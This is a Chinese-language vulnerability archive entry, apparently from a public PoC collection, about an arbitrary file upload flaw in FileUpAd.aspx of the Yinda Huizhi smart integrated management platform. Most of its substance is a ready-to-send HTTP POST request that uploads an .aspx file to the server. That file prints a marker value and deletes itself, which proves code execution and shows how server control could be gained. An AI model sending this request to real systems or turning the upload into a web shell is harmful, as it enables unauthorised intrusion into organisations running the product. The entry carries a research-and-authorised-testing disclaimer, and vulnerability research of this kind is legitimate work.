---
title: 银达汇智 智慧综合管理平台 FileUpAd.aspx 任意文件上传漏洞
cve: ''
severity: 严重
type: 任意文件上传
vendor: ''
product: 银达汇智智慧综合管理平台
published: '2024-04-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-6671.html
biupoc_url: https://poc.biu.life/ti/7N-ERI4Hj2duYAerEzcdLgpr4kZOjjB2znKZ2AsVsNSmgyVgLt0GImUD7YtNtwrAanmbR98Vk28PghnxihQMAVHig057bA_6p9Cgg1KJQluppuzf-bRaFCHmnVxzt67krIuxHUxQsA
references:
- https://www.ddpoc.com/DVB-2024-6671.html
---

# 银达汇智 智慧综合管理平台 FileUpAd.aspx 任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/7N-ERI4Hj2duYAerEzcdLgpr4kZOjjB2znKZ2AsVsNSmgyVgLt0GImUD7YtNtwrAanmbR98Vk28PghnxihQMAVHig057bA_6p9Cgg1KJQluppuzf-bRaFCHmnVxzt67krIuxHUxQsA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：任意文件上传
- **影响产品**：银达汇智智慧综合管理平台
- **收录日期**：2024-04-09
- **PoC 状态**：Public

## 描述

福建银达汇智信息科技股份有限公司 智慧综合管理平台 存在任意文件上传漏洞，攻击者可以上传任意文件获取服务器权限

## PoC

```http
POST /Module/FileUpPage/FileUpAd.aspx?file_tmid=bdkx HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 261
Content-Type: multipart/form-data; boundary=----WebKitFormBoundarycqjvycfx
Cookie: ASP.NET_SessionId=vzlx4yv4akq1pzpzzkeumwqg
User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/[REDACTED] Safari/537.36

------WebKitFormBoundarycqjvycfx
Content-Disposition: form-data; name="File1"; filename="bdkx.aspx"
Content-Type: image/jpeg

<%@Page Language="C#"%>
<%Response.Write(40350*43697);System.IO.File.Delete(Request.PhysicalPath);%>
------WebKitFormBoundarycqjvycfx--
```

独立文件：[`pocs/2024/2024_银达汇智-智慧综合管理平台-fileupad-aspx-任意文件上传漏洞.http`](../../pocs/2024/2024_银达汇智-智慧综合管理平台-fileupad-aspx-任意文件上传漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2024-6671.html
